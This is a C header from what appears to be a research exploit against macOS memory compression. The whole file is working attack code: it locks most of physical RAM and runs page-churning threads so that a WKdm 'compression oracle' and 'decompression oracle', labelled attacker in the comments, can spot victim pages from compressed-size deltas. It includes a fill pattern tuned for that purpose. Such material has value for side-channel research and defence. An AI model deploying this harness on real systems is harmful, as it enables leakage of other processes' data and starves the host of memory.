#ifndef PRESSURE_H
#define PRESSURE_H

#include <assert.h>
#include <errno.h>
#include <pthread.h>
#include <stdatomic.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/sysctl.h>

#include <mach/mach.h>
#include <mach/mach_host.h>

#include "common.h"

#define ONE_GB ((size_t)1024 * 1024 * 1024)
#define CHURN_RAM_PCT 80

typedef struct {
  uint8_t* base;
  uint8_t* end;
  uint8_t* head;
  uint8_t* tail;
  volatile int*  stop_flag;
  volatile int*  pause_flag;   /* set to 1 to pause; worker spins while set */
  _Atomic int    is_paused;    /* worker sets 1 while paused, 0 when running */
  int core_tag;
  const uint8_t* fill_buf;    /* static pattern written on each page touch */
} churn_worker_t;

typedef struct {
  uint8_t* wired;
  size_t wire_bytes;

  uint8_t* churn_map;
  size_t churn_map_sz;

  churn_worker_t* workers;
  pthread_t* threads;
  int n_workers;
  volatile int stop_bg;
  volatile int pause_bg;   /* set to 1 to pause all workers; spin-based, no sleep */

  /* Static fill pattern used for all churn pages (not single-value so WKdm
   * compresses each copy independently to the same known size). */
  uint8_t churn_fill[PAGE_SZ];

  /* Compressed size of one churn page (rounded to 64-byte alignment).
   * Set by setup_pressure after measuring the fill pattern. */
  uint64_t churn_S;
} pressure_t;

#ifndef MLOCK_MAX_ATTEMPTS
#define MLOCK_MAX_ATTEMPTS 10
#endif

/*
 * Churn worker thread: continuously cycles pages (memcpy head + madvise
 * DONTNEED tail).  Spins in place when pause_flag is set - no sleeps.
 */
static void* churn_worker_main(void* arg) {
  churn_worker_t* w = (churn_worker_t*)arg;
  pin_perf_core(w->core_tag);
  while (!*(w->stop_flag)) {
    /* Spin while paused, signalling is_paused so main thread can tell. */
    if (*(w->pause_flag)) {
      atomic_store_explicit(&w->is_paused, 1, memory_order_release);
      while (*(w->pause_flag) && !*(w->stop_flag)) {}
      atomic_store_explicit(&w->is_paused, 0, memory_order_release);
      continue;
    }

    /* Write head page: if fill_buf is set (decomp oracle), copy the full
     * unique-upper22 pattern so WKdm compresses every churn page to the same
     * known size (churn_S ~ 1152 bytes), enabling residue-based classification.
     * If fill_buf is NULL (compression oracle), just touch one word - faster,
     * and churn pages contribute negligible deltas as zero pages. */
    if (w->fill_buf) {
      memcpy(w->head, w->fill_buf, PAGE_SZ);
    } else {
      *(uint32_t*)w->head = 0u;
    }
    w->head += PAGE_SZ;
    if (w->head >= w->end) w->head = w->base;

    madvise(w->tail, PAGE_SZ, MADV_DONTNEED);
    w->tail += PAGE_SZ;
    if (w->tail >= w->end) w->tail = w->base;
  }
  return NULL;
}

/*
 * Pause all workers and spin until they are all paused.  No sleeps.
 * After this returns, no new pages are being cycled.
 */
static __attribute__((unused)) void pause_workers(pressure_t* p) {
  p->pause_bg = 1;
  for (int i = 0; i < p->n_workers; i++) {
    while (!atomic_load_explicit(&p->workers[i].is_paused, memory_order_acquire)) {}
  }
}

/*
 * Resume all workers.
 */
static __attribute__((unused)) void resume_workers(pressure_t* p) {
  p->pause_bg = 0;
}

/*
 * Wire as much physical RAM as possible via mlock, leaving `margin` bytes
 * of headroom below the kernel's user wire limit. Retries on transient
 * failures (EAGAIN/ENOMEM) up to MLOCK_MAX_ATTEMPTS times.
 */
static inline int setup_wired_region(pressure_t* p, uint64_t phys, size_t margin) {
  for (int attempt = 1; attempt <= MLOCK_MAX_ATTEMPTS; attempt++) {
    uint64_t wire_limit = get_user_wire_limit_bytes();
    uint64_t current_wired = get_current_wired_bytes();

    if (wire_limit <= current_wired + margin) {
      LOG_WARN("mlock try %d: no headroom (limit=%.2fGB, wired=%.2fGB, margin=%.2fGB)\n", attempt,
               (double)wire_limit / ONE_GB, (double)current_wired / ONE_GB, (double)margin / ONE_GB);
      continue;
    }
    uint64_t available = wire_limit - current_wired - margin;
    size_t try_wire = (size_t)(available / PAGE_SZ) * PAGE_SZ;
    if (try_wire == 0) {
      LOG_WARN("mlock try %d: available region too small\n", attempt);
      continue;
    }

    LOG_INFO("mlock try %d: limit %.2fGB, wired-now %.2fGB, target %.2fGB (%.1f%% of phys)\n", attempt,
                 (double)wire_limit / ONE_GB, (double)current_wired / ONE_GB, (double)try_wire / ONE_GB,
                 100.0 * ((double)try_wire / (double)phys));

    p->wired = (uint8_t*)mmap(NULL, try_wire, PROT_READ | PROT_WRITE, MAP_ANON | MAP_PRIVATE, -1, 0);
    if (p->wired == MAP_FAILED) {
      int err = errno;
      p->wired = NULL;
      LOG_INFO("mlock retry %d: mmap failed: %s\n", attempt, strerror(err));
      continue;
    }

    for (size_t off = 0; off < try_wire; off += PAGE_SZ) {
      p->wired[off] = 0x42;
    }

    if (mlock(p->wired, try_wire) == 0) {
      p->wire_bytes = try_wire;
      return 0;
    }

    int err = errno;
    munmap(p->wired, try_wire);
    p->wired = NULL;

    if (err != EAGAIN && err != ENOMEM) {
      LOG_ERROR("mlock failed: %s\n", strerror(err));
      return -1;
    }
    LOG_INFO("mlock retry %d: mlock failed: %s\n", attempt, strerror(err));
  }

  LOG_ERROR("mlock failed after retries\n");
  return -1;
}

/*
 * Set up memory pressure: mlock most of RAM, then split the remaining
 * physical memory into per-worker churn ring buffers. Each worker keeps
 * win_pct% of its region resident while cycling the rest via MADV_DONTNEED.
 */
/*
 * use_unique_fill=0 (compression oracle, attacker):
 *   Zero fill -> churn_S=64, workers use single-word touch (fast path).
 *   The exact-delta check (delta==128 or 192) works because zero-page
 *   co-compressions contribute multiples of 64, leaving no residue noise.
 *
 * use_unique_fill=1 (decompression oracle, attacker_decomp):
 *   Unique-upper22 fill -> churn_S~1152, workers memcpy full pattern.
 *   Residue check: (step % churn_S) ∈ {128,192} identifies victim pages.
 */
static __attribute__((unused)) int setup_pressure(pressure_t* p, uint64_t phys, int margin_mb, int window_pct,
                                                  int workers, int core_tag_base, int use_unique_fill) {
  memset(p, 0, sizeof(*p));

  if (use_unique_fill) {
    /* Unique-upper22 fill: 256 words with distinct upper-22-bit values
     * (guaranteed WKdm MISSes on first occurrence), rest zero.  All churn
     * pages carry identical content -> same compressed size churn_S ~ 1152. */
    uint32_t* words = (uint32_t*)p->churn_fill;
    for (int i = 0; i < 256; i++) {
      words[i] = 0x80000000u | ((uint32_t)(i + 1) << 10);
    }
    /* rest already zero from memset above */
  } else {
    /* Zero fill - kernel stores zero pages as a compact token, so
     * co-compressed churn pages contribute multiples of 64 bytes and
     * the exact-equality delta check (128 or 192) still works. */
    memset(p->churn_fill, 0, PAGE_SZ);
  }

  size_t margin = (size_t)margin_mb * 1024 * 1024;
  if (setup_wired_region(p, phys, margin) < 0) {
    return -1;
  }

  /* Churn region: CHURN_RAM_PCT% of remaining RAM. */
  size_t churn_pages_total = (((phys - p->wire_bytes) / PAGE_SZ) * CHURN_RAM_PCT) / 100;
  size_t pages_per_worker = churn_pages_total / (size_t)workers;
  size_t window_pages = (pages_per_worker * (size_t)window_pct) / 100;

  size_t churn_pages_used = pages_per_worker * (size_t)workers;
  p->churn_map_sz = churn_pages_used * PAGE_SZ;
  p->churn_map = (uint8_t*)mmap(NULL, p->churn_map_sz, PROT_READ | PROT_WRITE, MAP_ANON | MAP_PRIVATE, -1, 0);
  if (p->churn_map == MAP_FAILED) {
    p->churn_map = NULL;
    return -1;
  }

  p->workers = (churn_worker_t*)calloc((size_t)workers, sizeof(churn_worker_t));
  if (!p->workers) {
    return -1;
  }

  p->n_workers = workers;
  p->stop_bg = 0;
  p->pause_bg = 0;

  for (int i = 0; i < workers; i++) {
    churn_worker_t* w = &p->workers[i];
    w->base = p->churn_map + (size_t)i * pages_per_worker * PAGE_SZ;
    w->end = w->base + pages_per_worker * PAGE_SZ;
    w->tail = w->base;
    w->head = w->base + window_pages * PAGE_SZ;
    if (w->head >= w->end) {
      w->head = w->base;
    }
    w->stop_flag  = &p->stop_bg;
    w->pause_flag = &p->pause_bg;
    atomic_store_explicit(&w->is_paused, 0, memory_order_relaxed);
    w->core_tag   = core_tag_base + i;
    w->fill_buf   = use_unique_fill ? p->churn_fill : NULL;
    for (size_t j = 0; j < window_pages; j++) {
      if (use_unique_fill) {
        memcpy(w->base + j * PAGE_SZ, p->churn_fill, PAGE_SZ);
      }
      /* else: leave window pages zero (faulted on first write by worker) */
    }
  }

  p->threads = (pthread_t*)calloc((size_t)p->n_workers, sizeof(pthread_t));
  if (!p->threads) {
    return -1;
  }
  for (int i = 0; i < p->n_workers; i++) {
    if (pthread_create(&p->threads[i], NULL, churn_worker_main, &p->workers[i]) != 0) {
      return -1;
    }
  }

  /* Measure compressed size of one churn page; store in pressure_t for oracle use. */
  {
    uint32_t comp_buf[WORDS_PER_PAGE * 2];
    size_t raw_s = wkdm_compress((uint32_t*)p->churn_fill, comp_buf, WORDS_PER_PAGE, NULL);
    p->churn_S = (raw_s + 63u) & ~(uint64_t)63u;
    LOG_INFO("churn: workers=%d pages/worker=%zu churn_S=%llu core-tags=%d..%d\n",
             workers, pages_per_worker, (unsigned long long)p->churn_S,
             core_tag_base, core_tag_base + workers - 1);
    /* NOTE: churn_S <= 192 is only a problem for the decompression oracle
     * (attacker_decomp).  The compression oracle (attacker) uses exact-delta
     * comparison and does not rely on churn_S, so no guard is needed here. */
  }
  return 0;
}

static __attribute__((unused)) void teardown_pressure(pressure_t* p) {
  if (!p) {
    return;
  }

  p->stop_bg = 1;
  for (int i = 0; i < p->n_workers; i++) {
    pthread_join(p->threads[i], NULL);
  }
  free(p->threads);
  p->threads = NULL;

  free(p->workers);
  p->workers = NULL;
  p->n_workers = 0;

  if (p->wired) {
    munlock(p->wired, p->wire_bytes);
    munmap(p->wired, p->wire_bytes);
    p->wired = NULL;
    p->wire_bytes = 0;
  }
  if (p->churn_map) {
    munmap(p->churn_map, p->churn_map_sz);
    p->churn_map = NULL;
    p->churn_map_sz = 0;
  }
}

#endif /* PRESSURE_H */
